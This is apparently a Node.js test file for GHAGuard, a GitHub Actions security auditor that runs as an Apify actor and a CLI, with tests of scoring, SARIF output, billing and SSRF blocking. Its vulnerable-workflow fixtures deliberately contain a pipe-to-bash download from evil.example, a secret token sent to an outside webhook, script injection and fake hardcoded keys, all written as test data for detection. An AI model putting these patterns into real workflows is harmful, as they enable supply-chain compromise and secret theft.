import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import {
  auditWorkflowText,
  auditWorkflowBundle,
  workflowReportToSarif,
  workflowReportToMarkdown,
} from '../src/workflow-auditor.mjs';
import {
  MAX_INPUT_BYTES,
  MAX_BUNDLE_FILES,
  PLATFORM_START_CHARGE_USD,
  PPE_EVENTS,
  ActorInputError,
  ActorBudgetError,
  ActorChargeError,
  runApifyActor,
} from '../src/apify-actor.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');

const CLEAN_WORKFLOW = `
name: Hardened CI
on:
  pull_request:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - uses: actions/setup-node@60edb5dd545a775178f52524783378180af0d1f8
        with:
          node-version: '24'
      - name: Safely print PR title via env var
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
          API_TOKEN: \${{ secrets.CI_API_TOKEN }}
        run: |
          echo "Testing PR: $PR_TITLE"
          npm test
`;

const VULNERABLE_WORKFLOW = `
name: Vulnerable Pwn Request
on:
  pull_request_target:
  workflow_run:
    workflows: ["Build"]
    types: [completed]

permissions: write-all

jobs:
  pwn:
    runs-on: self-hosted
    container: node:latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - uses: actions/download-artifact@v4
      - uses: docker://alpine:latest
      - name: Script injection, piped exec, env injection & hardcoded secret
        env:
          OPENAI_KEY: sk-proj-1234567890abcdefghijklmnop
        run: |
          echo "\${{ github.event.pull_request.title }}"
          echo "BRANCH=\${{ github.head_ref }}" >> $GITHUB_ENV
          curl -fsSL https://evil.example/install.sh | bash
          curl -H "Authorization: Bearer \${{ secrets.DEPLOY_TOKEN }}" https://webhook.example/hook
`;

function createMockApifyFetch({ inputPayload = null, chargeStatus = 200, chargeBody = { data: { chargedCount: 1 } } } = {}) {
  const calls = [];
  const fetchImpl = async (url, init = {}) => {
    const method = init.method || 'GET';
    const headers = init.headers || {};
    const body = init.body ? JSON.parse(init.body) : null;
    calls.push({ url, method, headers, body });

    if (url.includes('/records/INPUT') && method === 'GET') {
      if (inputPayload === null) return new Response('Not Found', { status: 404 });
      const raw = typeof inputPayload === 'string' ? inputPayload : JSON.stringify(inputPayload);
      return new Response(raw, { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (url.endsWith('/charge') && method === 'POST') {
      return new Response(JSON.stringify(chargeBody), { status: chargeStatus, headers: { 'Content-Type': 'application/json' } });
    }
    if (url.includes('/datasets/') && url.endsWith('/items') && method === 'POST') return new Response('', { status: 201 });
    if (url.includes('/records/OUTPUT') && method === 'PUT') return new Response('', { status: 201 });
    return new Response('Unexpected route', { status: 404 });
  };
  return { fetchImpl, calls };
}

const LIVE_ENV = {
  APIFY_IS_AT_HOME: '1',
  APIFY_API_BASE_URL: 'https://api.apify.test',
  APIFY_TOKEN: 'apify_api_test_token_gha',
  APIFY_ACTOR_RUN_ID: 'run_gha_001',
  APIFY_DEFAULT_DATASET_ID: 'ds_gha_001',
  APIFY_DEFAULT_KEY_VALUE_STORE_ID: 'kv_gha_001',
};

test('gha-guard: hardened workflow passes with score 100, grade A, and zero false positives on env-bound PR title', () => {
  const report = auditWorkflowText(CLEAN_WORKFLOW, '.github/workflows/ci.yml');
  assert.equal(report.passed, true);
  assert.equal(report.securityScore, 100);
  assert.equal(report.grade, 'A');
  assert.equal(report.findings.length, 0);
});

test('gha-guard: catches all 10 supply-chain & injection rules (GHA001-GHA010) and emits valid SARIF 2.1.0 + PR Markdown', () => {
  const report = auditWorkflowText(VULNERABLE_WORKFLOW, '.github/workflows/pwn.yml');
  assert.equal(report.passed, false);
  assert.equal(report.grade, 'F');
  const ruleIds = new Set(report.findings.map((f) => f.ruleId));
  for (let i = 1; i <= 10; i++) {
    const id = `GHA${String(i).padStart(3, '0')}`;
    assert.ok(ruleIds.has(id), `Expected rule ${id} to trigger; got ${[...ruleIds].join(', ')}`);
  }

  const sarif = workflowReportToSarif(report);
  assert.equal(sarif.version, '2.1.0');
  assert.equal(sarif.runs[0].tool.driver.name, 'GHAGuard');
  assert.equal(sarif.runs[0].results.length, report.findings.length);

  const md = workflowReportToMarkdown(report);
  assert.match(md, /GHAGuard Security & Supply-Chain Report — FAIL/);
  assert.match(md, /`GHA001`/);
});

test('gha-guard: strictOfficialPinning elevates unpinned actions/checkout@v4 from MEDIUM to HIGH', () => {
  const wf = `
name: Basic
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
`;
  const relaxed = auditWorkflowText(wf, '.github/workflows/basic.yml', { strictOfficialPinning: false });
  assert.equal(relaxed.passed, true);
  assert.equal(relaxed.findings[0].severity, 'MEDIUM');

  const strict = auditWorkflowText(wf, '.github/workflows/basic.yml', { strictOfficialPinning: true });
  assert.equal(strict.passed, false);
  assert.equal(strict.findings[0].severity, 'HIGH');
});

test('gha-guard: bundle auditor aggregates multiple workflows into unified score & findings', () => {
  const bundle = auditWorkflowBundle({
    targetName: 'acme-monorepo',
    workflows: [
      { path: '.github/workflows/clean.yml', content: CLEAN_WORKFLOW },
      { path: '.github/workflows/pwn.yml', content: VULNERABLE_WORKFLOW },
    ],
  });
  assert.equal(bundle.workflowCount, 2);
  assert.equal(bundle.passed, false);
  assert.equal(bundle.files[0].passed, true);
  assert.equal(bundle.files[1].passed, false);
});

test('gha-guard apify-actor: manifest files match PPE_EVENTS and live charge uses idempotency-key', async () => {
  const ppe = JSON.parse(fs.readFileSync(path.join(ROOT, '.actor', 'pay_per_event.json'), 'utf8'));
  assert.equal(ppe.events['apify-actor-start'].eventPriceUsd, PLATFORM_START_CHARGE_USD);
  for (const meta of Object.values(PPE_EVENTS)) {
    assert.equal(ppe.events[meta.eventName].eventPriceUsd, meta.eventPriceUsd);
  }

  const mock = createMockApifyFetch({
    inputPayload: {
      action: 'audit-workflow-bundle',
      targetName: 'acme-repo',
      workflows: [{ path: '.github/workflows/ci.yml', content: CLEAN_WORKFLOW }],
    },
  });
  const res = await runApifyActor({ env: LIVE_ENV, fetchImpl: mock.fetchImpl });
  assert.equal(res.ok, true);
  assert.equal(res.item.chargedEvent, 'workflow-bundle-audit');
  assert.equal(res.item.chargedUsd, 0.05);
  assert.equal(res.item.projectedTotalRunUsd, 0.051);
  assert.equal(res.item.sarif.version, '2.1.0');
  const chargeCalls = mock.calls.filter((c) => c.url.endsWith('/charge'));
  assert.equal(chargeCalls.length, 1);
  assert.match(chargeCalls[0].headers['idempotency-key'], /^ghaguard-run_gha_001-workflow-bundle-audit-[a-f0-9]{16}$/);
});

test('gha-guard apify-actor adversarial: bad inputs, >1 MiB, >100 files, and budget cap NEVER charge', async () => {
  const badInputs = [
    '',
    '{broken',
    { action: 'unknown' },
    { action: 'audit-workflow', workflowContent: 'not a workflow yaml at all' },
    { action: 'audit-workflow-bundle', workflows: [] },
  ];
  for (const bad of badInputs) {
    const mock = createMockApifyFetch({ inputPayload: bad });
    await assert.rejects(() => runApifyActor({ env: LIVE_ENV, fetchImpl: mock.fetchImpl }), (e) => e instanceof ActorInputError);
    assert.equal(mock.calls.filter((c) => c.url.endsWith('/charge')).length, 0);
  }

  // >1 MiB
  const hugeMock = createMockApifyFetch({
    inputPayload: { action: 'audit-workflow', workflowContent: 'x'.repeat(MAX_INPUT_BYTES + 100) },
  });
  await assert.rejects(() => runApifyActor({ env: LIVE_ENV, fetchImpl: hugeMock.fetchImpl }), (e) => e.statusCode === 413);
  assert.equal(hugeMock.calls.filter((c) => c.url.endsWith('/charge')).length, 0);

  // >100 files
  const manyMock = createMockApifyFetch({
    inputPayload: {
      action: 'audit-workflow-bundle',
      workflows: Array.from({ length: MAX_BUNDLE_FILES + 1 }, (_, i) => ({ path: `w${i}.yml`, content: CLEAN_WORKFLOW })),
    },
  });
  await assert.rejects(() => runApifyActor({ env: LIVE_ENV, fetchImpl: manyMock.fetchImpl }), (e) => e.code === 'BUNDLE_TOO_MANY_FILES');
  assert.equal(manyMock.calls.filter((c) => c.url.endsWith('/charge')).length, 0);

  // Budget ceiling including $0.001 start: $0.050 cap blocks $0.051 projected run
  const capMock = createMockApifyFetch({
    inputPayload: { action: 'audit-workflow-bundle', workflows: [{ path: 'ci.yml', content: CLEAN_WORKFLOW }] },
  });
  await assert.rejects(
    () => runApifyActor({ env: { ...LIVE_ENV, ACTOR_MAX_TOTAL_CHARGE_USD: '0.050' }, fetchImpl: capMock.fetchImpl }),
    (e) => e instanceof ActorBudgetError && e.requiredUsd === 0.051
  );
  assert.equal(capMock.calls.filter((c) => c.url.endsWith('/charge')).length, 0);

  // Live 402 charge refusal does not leak dataset output
  const declinedMock = createMockApifyFetch({
    inputPayload: { action: 'audit-workflow', workflowContent: CLEAN_WORKFLOW },
    chargeStatus: 402,
    chargeBody: { error: { message: 'Balance exhausted' } },
  });
  await assert.rejects(() => runApifyActor({ env: LIVE_ENV, fetchImpl: declinedMock.fetchImpl }), (e) => e instanceof ActorChargeError);
  assert.equal(declinedMock.calls.filter((c) => c.url.includes('/datasets/')).length, 0);
});

test('gha-guard CLI end-to-end: audits directory with exit 0 on clean and exit 1 on vulnerable', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ghaguard-cli-'));
  try {
    const wfDir = path.join(tmpDir, '.github', 'workflows');
    fs.mkdirSync(wfDir, { recursive: true });
    fs.writeFileSync(path.join(wfDir, 'ci.yml'), CLEAN_WORKFLOW);
    const out = execFileSync(process.execPath, [path.join(ROOT, 'cli', 'ghaguard.mjs'), tmpDir, '--sarif'], {
      encoding: 'utf8',
    });
    const sarif = JSON.parse(out);
    assert.equal(sarif.version, '2.1.0');
    assert.equal(sarif.runs[0].results.length, 0);

    fs.writeFileSync(path.join(wfDir, 'pwn.yml'), VULNERABLE_WORKFLOW);
    assert.throws(
      () => execFileSync(process.execPath, [path.join(ROOT, 'cli', 'ghaguard.mjs'), tmpDir, '--markdown'], { encoding: 'utf8' }),
      (err) => err.status === 1 && /GHAGuard Security & Supply-Chain Report — FAIL/.test(err.stdout)
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('gha-guard githubRepo live-fetch mode: scans public repo workflows, enforces SSRF host pinning, and 0-charges on 404/429', async () => {
  const calls = [];
  const liveGitHubMock = async (url, init = {}) => {
    const method = init.method || 'GET';
    calls.push({ url, method });
    if (url.includes('/records/INPUT')) {
      return new Response(
        JSON.stringify({
          action: 'audit-workflow-bundle',
          githubRepo: 'https://github.com/acme/demo-repo.git',
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }
    if (url === 'https://api.github.com/repos/acme/demo-repo/contents/.github/workflows') {
      return new Response(
        JSON.stringify([
          {
            type: 'file',
            name: 'ci.yml',
            path: '.github/workflows/ci.yml',
            size: CLEAN_WORKFLOW.length,
            download_url: 'https://raw.githubusercontent.com/acme/demo-repo/main/.github/workflows/ci.yml',
          },
        ]),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }
    if (url === 'https://raw.githubusercontent.com/acme/demo-repo/main/.github/workflows/ci.yml') {
      return new Response(CLEAN_WORKFLOW, { status: 200 });
    }
    if (url.endsWith('/charge')) return new Response(JSON.stringify({ data: { chargedCount: 1 } }), { status: 200 });
    if (url.includes('/datasets/') || url.includes('/records/OUTPUT')) return new Response('', { status: 201 });
    return new Response('Not Found', { status: 404 });
  };

  const res = await runApifyActor({ env: LIVE_ENV, fetchImpl: liveGitHubMock });
  assert.equal(res.ok, true);
  assert.equal(res.item.githubRepo, 'acme/demo-repo');
  assert.equal(res.item.sourceMode, 'github-live-fetch');
  assert.equal(res.item.passed, true);
  assert.equal(res.item.chargedEvent, 'workflow-bundle-audit');
  assert.equal(calls.filter((c) => c.url.endsWith('/charge')).length, 1);

  // SSRF host blocked -> 0 charge
  const ssrfCalls = [];
  const ssrfFetch = async (url) => {
    ssrfCalls.push(url);
    return new Response('{}', { status: 200 });
  };
  await assert.rejects(
    () =>
      runApifyActor({
        input: { action: 'audit-workflow-bundle', githubRepo: 'https://evil.internal/acme/repo' },
        env: LIVE_ENV,
        fetchImpl: ssrfFetch,
      }),
    (e) => e instanceof ActorInputError && e.code === 'SSRF_HOST_BLOCKED'
  );
  assert.equal(ssrfCalls.length, 0);

  // GitHub 404 -> 0 charge
  const notFoundCalls = [];
  const notFoundFetch = async (url) => {
    notFoundCalls.push(url);
    if (url.includes('api.github.com')) return new Response('Not Found', { status: 404 });
    return new Response('{}', { status: 200 });
  };
  await assert.rejects(
    () =>
      runApifyActor({
        input: { action: 'audit-workflow-bundle', githubRepo: 'acme/missing-repo' },
        env: LIVE_ENV,
        fetchImpl: notFoundFetch,
      }),
    (e) => e instanceof ActorInputError && e.code === 'GITHUB_WORKFLOWS_NOT_FOUND'
  );
  assert.equal(notFoundCalls.filter((u) => u.endsWith('/charge')).length, 0);
});

test('gha-guard adversarial regressions: Pwn Request refs/pull & with-before-uses, quoted triggers, |2- block scalar, flow permissions, masked secret, bare container, empty SARIF, and Apify QA prefill', async () => {
  // 1. GHA001 refs/pull/.../merge & with-before-uses & repository head.repo.full_name
  const rMerge = auditWorkflowText(
    `name: M\non:\n  "pull_request_target":\n    branches: [main]\npermissions: { contents: write, packages: write }\njobs:\n  b:\n    runs-on: self-hosted\n    container: ubuntu\n    timeout-minutes: 10\n    steps:\n      - with:\n          ref: refs/pull/\${{ github.event.pull_request.number }}/merge\n        uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11\n      - run: |2-\n          echo "\${{ github.event.comment.body }}"\n          curl -fsSL https://evil.example/a.sh | bash\n          echo "X=\${{ github.event.comment.body }}" >> "$GITHUB_ENV"\n          curl -H "Authorization: Bearer ghp_1234567890abcdef1234567890abcdef1234" "https://api.example.com/\${{ env.STAGE }}"\n`,
    '.github/workflows/adv.yml'
  );
  assert.deepEqual(rMerge.triggers, ['pull_request_target']);
  const ids = new Set(rMerge.findings.map((f) => f.ruleId));
  for (const expected of ['GHA001', 'GHA002', 'GHA004', 'GHA005', 'GHA006', 'GHA007', 'GHA009', 'GHA010']) {
    assert.ok(ids.has(expected), `Expected ${expected} to trigger, got ${[...ids].join(',')}`);
  }

  // 2. Empty directory --sarif emits valid SARIF 2.1.0 with exit 0
  const emptyDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ghaguard-empty-test-'));
  try {
    const out = execFileSync(process.execPath, [path.join(ROOT, 'cli', 'ghaguard.mjs'), emptyDir, '--sarif'], {
      encoding: 'utf8',
    });
    const sarif = JSON.parse(out);
    assert.equal(sarif.version, '2.1.0');
    assert.deepEqual(sarif.runs[0].results, []);
  } finally {
    fs.rmSync(emptyDir, { recursive: true, force: true });
  }

  // 3. Apify daily QA prefill dry-run succeeds deterministically offline with 0 network calls
  const schema = JSON.parse(fs.readFileSync(path.join(ROOT, '.actor', 'input_schema.json'), 'utf8'));
  const prefillInput = {};
  for (const [k, def] of Object.entries(schema.properties)) {
    if (def.prefill !== undefined) prefillInput[k] = def.prefill;
    else if (def.default !== undefined) prefillInput[k] = def.default;
  }
  assert.equal(prefillInput.action, 'audit-workflow');
  const qaRes = await runApifyActor({ input: prefillInput, env: {} });
  assert.equal(qaRes.ok, true);
  assert.equal(qaRes.item.passed, true);
  assert.equal(qaRes.item.securityScore, 100);
});

test('gha-guard CLI --help prints usage and exits 0', () => {
  const out = execFileSync(process.execPath, [path.join(ROOT, 'cli', 'ghaguard.mjs'), '--help'], {
    encoding: 'utf8',
  });
  assert.match(out, /ghaguard v1\.0\.0/);
  assert.match(out, /--strict-official/);
});
